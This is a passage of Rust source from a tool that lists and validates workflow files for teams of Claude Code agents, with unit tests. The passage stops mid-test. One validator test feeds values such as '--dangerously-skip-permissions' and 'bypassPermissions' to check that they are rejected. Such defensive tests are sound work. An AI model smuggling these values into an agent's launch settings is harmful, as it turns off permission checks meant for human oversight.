            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => Err(there()),
            Err(e) => Err(format!("{kept_path}/{from} could not be put back: {e}")),
        }
    }

    /// The removed workflows of the person's own layer, or (PROJECT) of the repository REPO's own, the newest first
    /// (`REMOVED_MOST` at most); none when there is no `.removed`. A repository's are listed from the repository's
    /// folder down, none of its folders a link, and only its plain files.
    pub fn removed(&self, repo: &str, project: bool) -> Result<Vec<Removed>, Shut> {
        let (path, dir) = self.workflows_dir(repo, project);
        let kept = match dir.and_then(|d| d.sub(REMOVED)) {
            Ok(k) => k,
            Err(Shut::Gone) => return Ok(vec![]),
            Err(shut) => return Err(shut),
        };
        let kept_path = join(&path, REMOVED);
        let mut out: Vec<Removed> = kept
            .names()
            .ok_or(Shut::Unread)?
            .into_iter()
            .filter(|f| shown(f))
            .filter_map(|f| {
                let (name, at) = removed_name(&f)?;
                let plain = kept.has_file(&f) || (!project && kept.has_link(&f));
                plain.then(|| Removed {
                    name,
                    at,
                    file: join(&kept_path, &f),
                })
            })
            .collect();
        out.sort_by(|a, b| {
            b.at.total_cmp(&a.at)
                .then_with(|| removed_seq(&b.file).cmp(&removed_seq(&a.file)))
                .then_with(|| a.file.cmp(&b.file))
        });
        out.truncate(REMOVED_MOST);
        Ok(out)
    }
}

// ---------- every workflow, as the page of them shows each (情报 → 「工作流」) ----------

/// The most of a workflow file read where every workflow is only looked at (`Files::every`): a larger one is listed
/// as too large to be shown there (`too_large`), unread. That is no fault: the team's form reads a file whole, and
/// takes one that is right whatever its size.
pub const LOOK_MAX: u64 = 1 << 20;
/// The most workflow files of one folder looked at (`Files::every`): those after them, by name, are counted, not read.
pub const LOOK_MOST: usize = 100;
/// The most of what a step's skill says it is, in characters (`about_of`).
pub const ABOUT_MAX: usize = 300;
/// The most names of agents' skills a workflow is found to call on (`calls_in`).
pub const CALLS_MOST: usize = 40;
/// The most characters of one text of a file the page of every workflow is given (a name, an `about`, a rule, a
/// label, a default, a tool rule, a fault): more is cut, and said with `…`.
pub const SHOWN_MAX: usize = 2000;
/// The most rules of one workflow that page is given.
pub const SHOWN_RULES: usize = 50;
/// The most inputs of one workflow that page is given.
pub const SHOWN_INPUTS: usize = 30;
/// The most faults of one workflow that page is given: the rest are counted in a last line.
pub const SHOWN_FAULTS: usize = 30;
/// The most of the whole answer of `Files::every`, in bytes as the deck writes it (`json.dumps(…,
/// ensure_ascii=False)`). Past FULL_MAX the workflows left are given short: their id and file, unread (the name of a
/// workflow is then its file's), and a line that says so (`partial`); one that would not fit even so is counted
/// (`unlisted`), not given.
pub const ANSWER_MAX: usize = 4_000_000;
const FULL_MAX: usize = 3_500_000;
/// What a workflow given short says of itself.
pub const SHORT_LINE: &str = "not shown in full: this answer holds 4 MB at most";
/// The most bytes of files one answer of `Files::every` reads, its workflow files and skill files together. A file
/// is read only when what it may cost fits in what is left; past that, the workflows left are listed by their
/// files' names only, unread, with a line that says so (`unread`).
pub const READ_MOST: u64 = 64_000_000;
/// What a workflow not read says of itself.
pub const UNREAD_LINE: &str = "not read: this answer reads 64 MB of files at most";
/// The fault of a workflow file whose name cannot be shown (`shown`): it is given by its id and this alone, without
/// its file (which would be copied with what is in its name) and unread.
pub const UNSHOWN: &str = "its name cannot be shown: it holds a new line or another control character, or a character that turns the reading order or shows nothing";
/// The most of a skill file read there: one larger has more characters than a job keeps of all its skills together,
/// whatever they are (a character is at most four bytes, a line's end at least one).
const SKILL_READ_MAX: u64 = TEXTS_MAX as u64 * 4;

/// S, at most MOST characters: more is cut, and said with `…`.
fn cut(s: &str, most: usize) -> String {
    if s.chars().count() <= most {
        return s.to_string();
    }
    let mut out: String = s.chars().take(most.saturating_sub(1)).collect();
    out.push('…');
    out
}

/// The bytes of the plain file P (of the person's own, or of what the program ships: where its path leads), at most
/// MOST of them (`u64::MAX`: all): `Err(())` when it has more. None when it is no plain file or cannot be read.
/// Opened without waiting (a pipe of that name would otherwise hold the deck until something wrote); what is read is
/// what the descriptor is: a plain file (`fstat`). A repository's own is read by `inrepo::Dir` (`At::read`).
fn read_upto(p: &str, most: u64) -> Option<Result<Vec<u8>, ()>> {
    use std::os::unix::fs::OpenOptionsExt as _;
    let f = std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NONBLOCK | libc::O_NOCTTY)
        .open(p)
        .ok()?;
    crate::inrepo::read_open(f, most)
}

/// A skill file as the page has read it, once however many steps of however many workflows follow it: what it says
/// it is (`about_of`), the agents' skills it calls on (`calls_in`), and how many characters a job would keep of it
/// (nothing said of one too large to read). (Of a step whose skill is not read, the workflow's skills being too long
/// together already: nothing.)
#[derive(Clone, Default)]
struct Seen {
    about: String,
    calls: std::collections::BTreeSet<String>,
    chars: usize,
}

/// What one answer of `Files::every` has read: each skill file once however many steps follow it (by its path, and
/// whether it is a repository's own), and how many bytes of files in all (at most READ_MOST).
#[derive(Default)]
struct Reads {
    seen: std::collections::HashMap<(bool, String), Option<Seen>>,
    spent: u64,
}

impl Reads {
    /// The file AT, at most MOST bytes of it (`At::read`), read and counted; None, and nothing read, when what it may
    /// cost (MOST and a byte, to know it has more) does not fit in what is left of READ_MOST.
    fn read(&mut self, at: &At, most: u64) -> Option<Option<Result<Vec<u8>, ()>>> {
        if self.spent.saturating_add(most).saturating_add(1) > READ_MOST {
            return None;
        }
        let got = at.read(most);
        self.spent += match &got {
            Some(Ok(b)) => b.len() as u64,
            Some(Err(())) => most + 1,
            None => 0,
        };
        Some(got)
    }

    /// The skill file AT as the page sees it (`skill_seen`), read once for the answer; None (nothing read) when it
    /// does not fit in what is left of READ_MOST.
    fn skill(&mut self, at: &At) -> Option<Option<Seen>> {
        let key = (at.in_repo(), at.path.clone());
        if let Some(s) = self.seen.get(&key) {
            return Some(s.clone());
        }
        let s = skill_seen(self.read(at, SKILL_READ_MAX)?);
        self.seen.insert(key, s.clone());
        Some(s)
    }
}

/// A skill file as read for the page (`Reads::skill`); None as a job would have none: it is not there, or is not
/// UTF-8 (`texts`).
fn skill_seen(got: Option<Result<Vec<u8>, ()>>) -> Option<Seen> {
    match got? {
        Err(()) => Some(Seen {
            about: String::new(),
            calls: Default::default(),
            chars: TEXTS_MAX + 1,
        }),
        Ok(b) => {
            let t = crate::py::newlines(&String::from_utf8(b).ok()?);
            let mut calls = Default::default();
            calls_in(&t, &mut calls);
            Some(Seen {
                about: about_of(&t),
                calls,
                chars: t.chars().count(),
            })
        }
    }
}

/// S as one line of at most ABOUT_MAX characters: what is no character to show is a space.
fn one_line_of(s: &str) -> String {
    let flat: String = s
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect();
    let words = flat.split_whitespace().collect::<Vec<_>>().join(" ");
    if words.chars().count() > ABOUT_MAX {
        let cut: String = words.chars().take(ABOUT_MAX - 1).collect();
        format!("{}…", cut.trim_end())
    } else {
        words
    }
}

/// What a step's skill says it is: the `description` of its front matter where it has one, else the first sentence
/// of its first paragraph; one line, at most ABOUT_MAX characters. (A skill of a step is told to an agent and begins
/// by saying what it is for: "You are the planner of a team of coding agents.")
pub fn about_of(text: &str) -> String {
    let mut body = text.trim_start_matches('\u{feff}');
    if let Some(rest) = body.strip_prefix("---\n")
        && let Some(end) = rest.find("\n---")
    {
        for l in rest[..end].lines() {
            if let Some(d) = l.strip_prefix("description:") {
                let d = d.trim().trim_matches(['"', '\'']);
                if !d.is_empty() {
                    return one_line_of(d);
                }
            }
        }
        body = rest[end + 4..].split_once('\n').map_or("", |(_, b)| b);
    }
    let para: Vec<&str> = body
        .lines()
        .map(str::trim)
        .skip_while(|l| l.is_empty())
        .take_while(|l| !l.is_empty())
        .collect();
    let line = para.join(" ");
    let line = line.trim_start_matches('#').trim();
    let mut end = line.len();
    let mut it = line.char_indices().peekable();
    while let Some((i, c)) = it.next() {
        let next = it.peek().map(|(_, n)| *n);
        if matches!(c, '。' | '！' | '？')
            || (matches!(c, '.' | '!' | '?') && next.is_none_or(char::is_whitespace))
        {
            end = i + c.len_utf8();
            break;
        }
    }
    one_line_of(&line[..end])
}

/// Whether C is a character of Chinese, Japanese or Korean writing, whose words run on without a space between them
/// ("先用/memo查"): their radicals, signs and stops, kana and ideographs, Hangul, and the full-width forms.
fn cjk(c: char) -> bool {
    matches!(c as u32,
        0x2E80..=0x9FFF | 0xAC00..=0xD7AF | 0xF900..=0xFAFF | 0xFE30..=0xFE4F | 0xFF00..=0xFFEF | 0x20000..=0x3FFFF)
}

/// The agents' skills the text of a step's skill calls on by name, put in OUT: each `/NAME` that stands as a word of
/// its own (a skill of Claude Code is called so): at the start, or after a space, a quote, a bracket, a `*` or a
/// character of CJK writing. A path is no call: a name followed by `/`, or by `.` and more of a name (`/tmp/x`,
/// `/README.md`, `{{jobdir}}/PLAN.json`), nor is a name without a letter (`1 /2`). (A workflow's rules are told, not
/// followed as steps: "Do not use /deploy" calls on nothing. `Skill(NAME)` among a step's tools is the other way:
/// `every`.)
pub fn calls_in(text: &str, out: &mut std::collections::BTreeSet<String>) {
    let name_char = |c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | ':');
    for (i, _) in text.match_indices('/') {
        if out.len() >= CALLS_MOST {
            return;
        }
        let before = text[..i].chars().next_back();
        if before.is_some_and(|c| !(c.is_whitespace() || "`'\"(（「[*".contains(c) || cjk(c))) {
            continue;
        }
        let rest = &text[i + 1..];
        let end = rest.find(|c: char| !name_char(c)).unwrap_or(rest.len());
        let mut after = rest[end..].chars();
        let path = match after.next() {
            Some('/') => true,
            Some('.') => after.next().is_some_and(name_char),
            _ => false,
        };
        let name = rest[..end].trim_end_matches(':');
        if path
            || !name.starts_with(|c: char| c.is_ascii_alphanumeric())
            || !name.chars().any(|c| c.is_ascii_alphabetic())
            || name.len() > 64
        {
            continue;
        }
        out.insert(name.to_string());
    }
}

/// The skill a tool rule allows by name (`Skill(NAME)`, `Skill(NAME:*)`, `Skill(NAME *)`), if it is one.
fn skill_rule(rule: &str) -> Option<String> {
    let inner = rule.trim().strip_prefix("Skill(")?.strip_suffix(')')?;
    let name = inner
        .split([' ', ':'])
        .next()
        .unwrap_or("")
        .trim_end_matches('*');
    (!name.is_empty() && name.len() <= 64 && !name.contains(['(', ')', '/']))
        .then(|| name.to_string())
}

/// The names of the workflow files in the folder BASE/workflows of LAYER (the file names without `.json`), by name, at
/// most LOOK_MOST, and how many more there are; or why the folder was not listed. A project's folder is listed from
/// the repository's folder down, none of the folders a link, as its files are read (`names_of`).
fn names_in(layer: &str, base: &str) -> Result<(Vec<String>, usize), Shut> {
    let mut names = names_of(layer, base)?;
    names.sort();
    let more = names.len().saturating_sub(LOOK_MOST);
    names.truncate(LOOK_MOST);
    Ok((names, more))
}

/// The texts of the list V (what is no text left out), at most MOST of them, each cut at SHOWN_MAX characters.
fn texts_of(v: Option<&Value>, most: usize) -> Vec<Value> {
    v.and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(Value::as_str)
        .take(most)
        .map(|s| Value::String(cut(s, SHOWN_MAX)))
        .collect()
}

/// The text K of O, cut at MOST characters; None when it is not there or is no text.
fn text_of(o: &Map<String, Value>, k: &str, most: usize) -> Option<Value> {
    o.get(k)
        .and_then(Value::as_str)
        .map(|s| Value::String(cut(s, most)))
}

/// The faults FAULTS as the page is given them: at most SHOWN_FAULTS, each cut at SHOWN_MAX characters, and how many
/// more there are in a last line.
fn faults_shown(faults: &[String]) -> Value {
    let mut out: Vec<Value> = faults
        .iter()
        .take(SHOWN_FAULTS)
        .map(|f| Value::String(cut(f, SHOWN_MAX)))
        .collect();
    if faults.len() > SHOWN_FAULTS {
        out.push(Value::String(format!(
            "and {} more",
            faults.len() - SHOWN_FAULTS
        )));
    }
    Value::Array(out)
}

/// The size of V as the deck writes it in its answer, and the `, ` before it.
fn size(v: &Value) -> usize {
    crate::py::dumps(v, false).len() + 2
}

/// What is said of a workflow beside what its file says: which layer and project it is of, and whether one of the
/// person's own of its name is used in its place.
struct Of<'a> {
    from: &'a str,
    base: &'a str,
    repo: &'a str,
    project: Option<(&'a str, &'a str)>,
}

impl Files {
    /// Every workflow of every layer, as the page of them shows each (`look`): `{groups: [{from, dir, flows, more}],
    /// unlisted}`, what the program ships, the person's own, then each of PROJECTS ([(matter, title, repository)])
    /// that has a folder of its own, with its matter, title and repository; a project whose folder of workflows is a
    /// link, or lies under one, or cannot be read, by a group with no workflow that says why (`why`: `link`,
    /// `unread`). Read only, and bounded: at most LOOK_MOST files of a folder, each at most LOOK_MAX bytes, a skill
    /// file once however many use it and at most so large that it is too large to be kept, and a workflow's skills no
    /// further than they are found too long together; READ_MOST bytes of files read in all, the workflows past that
    /// listed unread (`unread`); each text given at most SHOWN_MAX characters; the whole answer at most ANSWER_MAX
    /// bytes, the workflows past FULL_MAX given short (`short`) and those past that counted in `unlisted`.
    pub fn every(&self, projects: &[(String, String, String)]) -> Value {
        self.every_read(projects).0
    }

    /// `every`, and how many bytes of files it read.
    fn every_read(&self, projects: &[(String, String, String)]) -> (Value, u64) {
        let mut reads = Reads::default();
        // (`{"groups": [`, `], "unlisted": N}`)
        let (mut used, mut full, mut unlisted, mut spent) = (64usize, true, 0usize, false);
        let mut groups = vec![];
        let shipped = join(&self.here, "teams");
        let mut all: Vec<(Of, Value)> = vec![
            (
                Of {
                    from: "shipped",
                    base: &shipped,
                    repo: "",
                    project: None,
                },
                json!({"from": "shipped", "dir": shipped}),
            ),
            (
                Of {
                    from: "own",
                    base: &self.own,
                    repo: "",
                    project: None,
                },
                json!({"from": "own", "dir": self.own}),
            ),
        ];
        let bases: Vec<String> = projects
            .iter()
            .map(|(_, _, repo)| self.layers(repo).swap_remove(0).1)
            .collect();
        for ((mid, title, repo), base) in projects.iter().zip(&bases) {
            all.push((
                Of {
                    from: "project",
                    base,
                    repo,
                    project: Some((mid.as_str(), title.as_str())),
                },
                json!({"from": "project", "matter": mid, "title": title, "repo": repo, "dir": base}),
            ));
        }
        for (of, mut g) in all {
            // (a project with no folder of its own has no group; one whose folder is a link or cannot be read has
            // one that says so: it is not left out without a word)
            let ((names, more), why) = match names_in(of.from, of.base) {
                Ok(found) => (found, None),
                Err(Shut::Gone) => ((vec![], 0), None),
                Err(shut) => (
                    (vec![], 0),
                    of.project
                        .map(|_| if shut == Shut::Link { "link" } else { "unread" }),
                ),
            };
            // (what was removed from the layer, newest first, each by its name and when: what the program ships is
            // never removed)
            let removed: Vec<Value> = if of.from == "shipped" {
                vec![]
            } else {
                self.removed(of.repo, of.from == "project")
                    .unwrap_or_default()
                    .into_iter()
                    .map(|r| json!({"id": r.name, "at": r.at, "file": r.file}))
                    .collect()
            };
            if of.project.is_some()
                && names.is_empty()
                && more == 0
                && why.is_none()
                && removed.is_empty()
            {
                continue;
            }
            g["flows"] = json!([]);
            g["more"] = json!(more);
            if let Some(why) = why {
                g["why"] = json!(why);
            }
            g["removed"] = Value::Array(removed);
            let skel = size(&g);
            if used + skel > ANSWER_MAX {
                unlisted += names.len() + more;
                continue;
            }
            used += skel;
            let mut flows = vec![];
            for n in &names {
                if full && !spent {
                    match self.look(of.from, of.base, of.repo, n, &mut reads) {
                        Some(mut c) => {
                            self.mark(&mut c, &of, n);
                            let s = size(&c);
                            if used + s <= FULL_MAX {
                                used += s;
                                flows.push(c);
                                continue;
                            }
                            full = false;
                        }
                        // (what is left of READ_MOST does not hold it: it and all after it are listed unread)
                        None => spent = true,
                    }
                }
                let mut c = if spent {
                    unread(of.from, of.base, n)
                } else {
                    short(of.from, of.base, n)
                };
                self.mark(&mut c, &of, n);
                let s = size(&c);
                if used + s <= ANSWER_MAX {
                    used += s;
                    flows.push(c);
                } else {
                    unlisted += 1;
                }
            }
            g["flows"] = Value::Array(flows);
            groups.push(g);
        }
        (json!({"groups": groups, "unlisted": unlisted}), reads.spent)
    }

    /// What is said of the workflow C (NAME) beside its file (`Of`): of a project's, its matter, title and repository
    /// and its key by the matter; of what the program ships, that one of the person's own of its name is used in its
    /// place (`covered`).
    fn mark(&self, c: &mut Value, of: &Of, name: &str) {
        if let Some((mid, title)) = of.project {
            c["key"] = json!(format!("project:{mid}:{name}"));
            c["matter"] = json!(mid);
            c["project"] = json!(title);
            c["repo"] = json!(of.repo);
        }
        // (of the person's own and what the program ships a name is used once, theirs first)
        if of.from == "shipped"
            && file_in(
                std::slice::from_ref(&self.own),
                "workflows",
                &format!("{name}.json"),
            )
            .is_some()
        {
            c["covered"] = json!("own");
        }
    }

    /// The workflow NAME of the layer FROM (its folder BASE; REPO for a project's), as the page shows it. A file that
    /// cannot be read, or has a fault (those a team's form says, and those of a file it does not list at all), is
    /// given by its id, file, names and faults only; one larger than LOOK_MAX by its id and file, as too large to be
    /// shown here (`too_large`: no fault). One that is right with what its file says, each of a kind the page shows
    /// (texts as texts, whole numbers as numbers, what is of another kind left out) and each text at most SHOWN_MAX
    /// characters: its names and what it is, what it asks for and offers (`inputs`, `defaults`), its limits and rules,
    /// each step with the agent that does it, how that is started and its skill (the file's name, where it is, what it
    /// says it is), and the agents' skills it calls on (`calls`). A name that cannot be shown is said so, unread
    /// (`head`). READS keeps the skill files read for this answer, and what it read in all: None, when what is left
    /// of READ_MOST does not hold what this one may cost (what was read of it is counted all the same).
    fn look(
        &self,
        from: &str,
        base: &str,
        repo: &str,
        name: &str,
        reads: &mut Reads,
    ) -> Option<Value> {
        let c = match head(from, base, name) {
            Ok(c) => c,
            Err(c) => return Some(c),
        };
        let bare = |mut c: Value, fault: &str| {
            c["faults"] = json!([fault]);
            Some(c)
        };
        if !a_name(name) {
            return bare(
                c,
                "its name can have only letters, digits, _, . and -: a team cannot ask for it by that name",
            );
        }
        let file = format!("{name}.json");
        let Some(at) = file_at(from, base, "workflows", &file) else {
            let link = from == "project"
                && match project_dir(base, "workflows") {
                    Ok(d) => d.has_link(&file),
                    Err(shut) => shut == Shut::Link,
                };
            return bare(
                c,
                if link {
                    "it is a link: what a repository brings is read from the repository itself, never from where a link in it points"
                } else {
                    "not a file that can be read"
                },
            );
        };
        let mut c = c;
        let bytes = match reads.read(&at, LOOK_MAX)? {
            None => return bare(c, "not a file that can be read"),
            Some(Err(())) => {
                c["faults"] = json!([]);
                c["too_large"] = json!(true);
                return Some(c);
            }
            Some(Ok(b)) => b,
        };
        let w = String::from_utf8(bytes)
            .ok()
            .and_then(|t| crate::py::loads(&t).ok());
        let Some(Value::Object(mut w)) = w else {
            return bare(
                c,
                "not a workflow that can be read (a JSON object with \"skills\")",
            );
        };
        // (what the program says of a file is not the file's to say)
        w.retain(|k, _| !k.starts_with('_'));
        w.insert("_from".into(), Value::String(from.into()));
        w.insert("_file".into(), Value::String(at.path.clone()));
        w.insert("_repo".into(), Value::String(repo.into()));
        for k in ["name", "name_en"] {
            c[k] = text_of(&w, k, SHOWN_MAX).unwrap_or_else(|| json!(""));
        }
        let skills_ok = w.get("skills").is_some_and(Value::is_object);
        let mut calls = std::collections::BTreeSet::new();
        let (mut list, mut missing, mut all) = (vec![], vec![], 0usize);
        for step in STEPS {
            let skill = w
                .get("skills")
                .filter(|v| crate::py::truthy(v))
                .and_then(|v| v.get(step))
                .map(crate::py::text)
                .unwrap_or_default();
            let path = if skills_ok {
                self.skill_file_of(&w, step)
            } else {
                None
            };
            let got = match &path {
                None => None,
                // (its skills are too long together already, which is a fault: no more of them is read)
                Some(_) if all > TEXTS_MAX => Some(Seen::default()),
                Some(at) => reads.skill(at)?,
            };
            match &got {
                Some(s) => {
                    all += s.chars;
                    let room = CALLS_MOST.saturating_sub(calls.len());
                    calls.extend(s.calls.iter().take(room).cloned());
                }
                None => missing.push(step),
            }
            let starts = STARTS.contains(&step);
            let h = if starts { how(&w, step) } else { Map::new() };
            let word = |k: &str| text_of(&h, k, SHOWN_MAX).unwrap_or_else(|| json!(""));
            let (allow, deny) = (
                texts_of(h.get("allow"), TOOLS_MOST),
                texts_of(h.get("deny"), TOOLS_MOST),
            );
            for r in allow.iter().filter_map(Value::as_str) {
                if let Some(n) = skill_rule(r)
                    && calls.len() < CALLS_MOST
                {
                    calls.insert(n);
                }
            }
            list.push(json!({
                "step": step, "starts": starts,
                // (a team's agents are Claude Code's for now; the step `back` is said to the session of the piece)
                "agent": "claude",
                "model": word("model"), "effort": word("effort"), "mode": word("mode"),
                "allow": allow, "deny": deny,
                "skill": cut(&skill, SHOWN_MAX), "skill_file": path.map(|at| at.path).unwrap_or_default(),
                "about": got.map(|s| s.about).unwrap_or_default(),
            }));
        }
        let said = faults(&w);
        let mut faults: Vec<String> = vec![];
        if !skills_ok {
            faults.push(
                "skills is not an object (plan, piece, back, accept: a skill file each)".into(),
            );
        }
        faults.extend(said);
        if skills_ok {
            faults.extend(text_faults_of(all, &missing));
        }
        c["faults"] = faults_shown(&faults);
        if !faults.is_empty() {
            return Some(c);
        }
        for k in ["about", "about_en"] {
            c[k] = text_of(&w, k, SHOWN_MAX).unwrap_or_else(|| json!(""));
        }
        let inputs: Vec<Value> = w
            .get("inputs")
            .and_then(Value::as_array)
            .into_iter()
            .flatten()
            .filter_map(|x| {
                let o = x.as_object()?;
                let mut i = Map::new();
                i.insert("name".into(), text_of(o, "name", SHOWN_MAX)?);
                for k in ["label", "label_en", "about", "about_en", "default"] {
                    if let Some(t) = text_of(o, k, SHOWN_MAX) {
                        i.insert(k.into(), t);
                    }
                }
                if let Some(b) = o.get("required").and_then(Value::as_bool) {
                    i.insert("required".into(), Value::Bool(b));
                }
                Some(Value::Object(i))
            })
            .take(SHOWN_INPUTS)
            .collect();
        c["inputs"] = Value::Array(inputs);
        let mut defaults = Map::new();
        if let Some(d) = w.get("defaults").and_then(Value::as_object) {
            if let Some(n) = d.get("n").and_then(Value::as_i64) {
                defaults.insert("n".into(), json!(n));
            }
            if let Some(t) = text_of(d, "check", SHOWN_MAX) {
                defaults.insert("check".into(), t);
            }
        }
        c["defaults"] = Value::Object(defaults);
        // (what the file does not say is what a team is given; what it says of another kind than a whole number is
        // left out, and is among its faults)
        for (k, d) in [
            ("n_max", 8),
            ("max_pieces", 12),
            ("tries", 2),
            ("rounds", 1),
        ] {
            match w.get(k) {
                None => c[k] = json!(d),
                Some(v) => {
                    if let Some(n) = v.as_i64() {
                        c[k] = json!(n);
                    }
                }
            }
        }
        c["rules"] = Value::Array(texts_of(w.get("rules"), SHOWN_RULES));
        c["step_list"] = Value::Array(list);
        c["calls"] = json!(calls.into_iter().collect::<Vec<_>>());
        Some(c)
    }
}

/// What is said of the workflow file NAME of the layer FROM (its folder BASE) before it is read: its id, layer, key
/// and file (`Ok`). Of a name that cannot be shown (`shown`: a new line in it, a character that turns the reading
/// order or shows nothing), its id, layer and key, and the fault that says so (`Err`): without its file, which would
/// be copied with what is in its name, and never read. A file whose path cannot be shown so (its folder's name) is
/// given without its file.
fn head(from: &str, base: &str, name: &str) -> Result<Value, Value> {
    let mut c = json!({"id": name, "from": from, "key": format!("{from}:{name}")});
    if !shown(name) {
        c["faults"] = json!([UNSHOWN]);
        return Err(c);
    }
    let file = join(&join(base, "workflows"), &format!("{name}.json"));
    if shown(&file) {
        c["file"] = json!(file);
    }
    Ok(c)
}

/// The workflow NAME of the layer FROM (its folder BASE) given short, past what the answer holds in full: its id and
/// its file, unread (its name is its file's), and the line that says it is not shown in full (`partial`).
fn short(from: &str, base: &str, name: &str) -> Value {
    head(from, base, name)
        .map(|mut c| {
            c["partial"] = json!(SHORT_LINE);
            c
        })
        .unwrap_or_else(|c| c)
}

/// The workflow NAME of the layer FROM (its folder BASE) past what one answer reads (READ_MOST): its id and its file,
/// unread (its name is its file's), and the line that says it was not read (`unread`).
fn unread(from: &str, base: &str, name: &str) -> Value {
    head(from, base, name)
        .map(|mut c| {
            c["unread"] = json!(UNREAD_LINE);
            c
        })
        .unwrap_or_else(|c| c)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn obj(v: Value) -> Map<String, Value> {
        v.as_object().unwrap().clone()
    }

    #[test]
    fn a_file_that_says_nothing_more_has_no_fault_and_starts_its_sessions_as_any_is() {
        let w =
            obj(json!({"skills": {"plan": "plan.md"}, "max_pieces": 12, "tries": 2, "rounds": 1}));
        assert!(faults(&w).is_empty());
        assert!(how(&w, "plan").is_empty() && how(&w, "piece").is_empty());
        assert_eq!(rules(&w), "");
        assert!(inputs(&w).is_empty());
    }

    #[test]
    fn a_step_s_own_words_go_over_the_workflow_s() {
        let w = obj(json!({
            "agent": {"model": "sonnet", "mode": "acceptEdits", "deny": ["WebSearch"]},
            "steps": {"plan": {"model": "opus", "mode": "auto"}},
        }));
        assert!(faults(&w).is_empty(), "{:?}", faults(&w));
        assert_eq!(
            Value::Object(how(&w, "plan")),
            json!({"model": "opus", "mode": "auto", "deny": ["WebSearch"]})
        );
        assert_eq!(
            Value::Object(how(&w, "piece")),
            json!({"model": "sonnet", "mode": "acceptEdits", "deny": ["WebSearch"]})
        );
    }

    #[test]
    fn what_a_command_line_would_read_as_its_own_is_a_fault() {
        for (w, why) in [
            (
                json!({"agent": {"model": "--dangerously-skip-permissions"}}),
                "agent.model",
            ),
            (json!({"agent": {"model": "a b"}}), "agent.model"),
            (
                json!({"agent": {"mode": "bypassPermissions"}}),
                "agent.mode",
            ),
            (json!({"agent": {"mode": "plan"}}), "agent.mode"),
            (json!({"agent": {"effort": "most"}}), "agent.effort"),
            (json!({"agent": {"allow": "Bash"}}), "agent.allow"),
            (json!({"agent": {"deny": ["a\nb"]}}), "agent.deny"),
            (json!({"agent": {"flags": ["--x"]}}), "agent.flags"),
            (json!({"agent": ["x"]}), "agent is not an object"),
            (json!({"steps": {"back": {"model": "opus"}}}), "steps.back"),
            (
                json!({"steps": {"piece": {"mode": "x"}}}),
                "steps.piece.mode",
            ),
            (json!({"rules": "be careful"}), "rules"),
            (json!({"rules": ["a\nb"]}), "rules"),
            (json!({"inputs": [{"name": "Goal"}]}), "inputs[0].name"),
            (json!({"inputs": [{"name": "goal"}]}), "{{goal}}"),
            (
                json!({"inputs": [{"name": "scope"}, {"name": "scope"}]}),
                "twice",
            ),
            (
                json!({"inputs": [{"name": "scope", "required": "yes"}]}),
                "required",
            ),
            (json!({"inputs": {"scope": ""}}), "inputs is a list"),
            (json!({"n_max": 9}), "n_max"),
            (json!({"tries": "two"}), "tries is a whole number, 1 to 5"),
            (json!({"tries": 0}), "tries"),
            (json!({"rounds": 99}), "rounds is a whole number, 0 to 5"),
            (json!({"max_pieces": 500}), "max_pieces"),
            (json!({"max_pieces": 5.5}), "max_pieces"),
            (
                json!({"n_max": 2, "defaults": {"n": 3}}),
                "defaults.n is more than n_max",
            ),
            (json!({"defaults": {"n": 0}}), "defaults.n"),
            (json!({"defaults": {"check": "a\nb"}}), "defaults.check"),
        ] {
            let f = faults(&obj(w.clone()));
            assert!(f.iter().any(|x| x.contains(why)), "{w}: {f:?}");
        }
    }

    #[test]
    fn a_job_keeps_all_its_file_says_and_one_that_kept_nothing_goes_on_as_it_was_begun() {
        let w = obj(json!({
            "name": "N", "skills": {"plan": "plan.md"}, "tries": 3, "agent": {"model": "sonnet"}, "rules": ["R"],
            "_from": "project", "_file": "/r/.sturnus/teams/workflows/n.json", "_repo": "/r",
        }));
        let texts = obj(json!({"plan": "Plan {{goal}}."}));
        let kept = said(&w, texts.clone());
        assert_eq!(
            Value::Object(kept.clone()),
            json!({"name": "N", "skills": {"plan": "plan.md"}, "tries": 3, "agent": {"model": "sonnet"}, "rules": ["R"],
                   "_from": "project", "_texts": {"plan": "Plan {{goal}}."}})
        );
        // the sum: the same for the same, another for another word of the file or of a skill
        assert_eq!(sum(&kept), sum(&said(&w, texts.clone())));
        assert_eq!(sum(&kept).len(), 64);
        let mut other = w.clone();
        other.insert("tries".into(), json!(4));
        assert_ne!(sum(&kept), sum(&said(&other, texts)));
        assert_ne!(
            sum(&kept),
            sum(&said(&w, obj(json!({"plan": "Plan {{goal}}!"}))))
        );
        // a job from before jobs kept anything: its file without what a file could not say then
        let mut file = w.clone();
        file.insert("_texts".into(), json!({"plan": "from a file"}));
        assert_eq!(
            Value::Object(as_before(file)),
            json!({"name": "N", "skills": {"plan": "plan.md"}, "tries": 3})
        );
    }

    #[test]
    fn rules_are_told_as_a_list_and_inputs_read_as_declared() {
        let w = obj(json!({
            "rules": ["Tests first.", " No new dependency. "],
            "inputs": [{"name": "scope", "default": "all of it"}, {"name": "ticket", "required": true}, {"name": "Bad"}],
        }));
        let r = rules(&w);
        assert!(r.ends_with("- Tests first.\n- No new dependency."), "{r}");
        assert_eq!(
            inputs(&w),
            vec![
                ("scope".to_string(), "all of it".to_string(), false),
                ("ticket".to_string(), String::new(), true)
            ]
        );
    }

    #[test]
    fn a_skill_says_what_it_is_in_its_first_sentence_or_its_description() {
        assert_eq!(
            about_of(
                "You are the planner of a team of coding agents. The team's goal, in the person's own words:\n\n<<<{{goal}}>>>\n"
            ),
            "You are the planner of a team of coding agents."
        );
        assert_eq!(
            about_of("\n\n# Check the work\nagainst what was asked:\n\nmore"),
            "Check the work against what was asked:"
        );
        assert_eq!(
            about_of("---\nname: x\ndescription: \"Reviews a diff\"\n---\nBody."),
            "Reviews a diff"
        );
        assert_eq!(
            about_of("---\nname: x\n---\n你是验收的人。看合并后的代码。"),
            "你是验收的人。"
        );
        assert_eq!(about_of("Run v1.2 first. Then"), "Run v1.2 first.");
        assert_eq!(about_of(""), "");
        let long = about_of(&"word ".repeat(200));
        assert_eq!(long.chars().count(), ABOUT_MAX);
        assert!(long.ends_with('…') && !long.contains('\n'));
    }

    #[test]
    fn an_agent_s_skill_is_called_by_its_slash_name_and_a_path_is_no_call() {
        let mut out = std::collections::BTreeSet::new();
        calls_in(
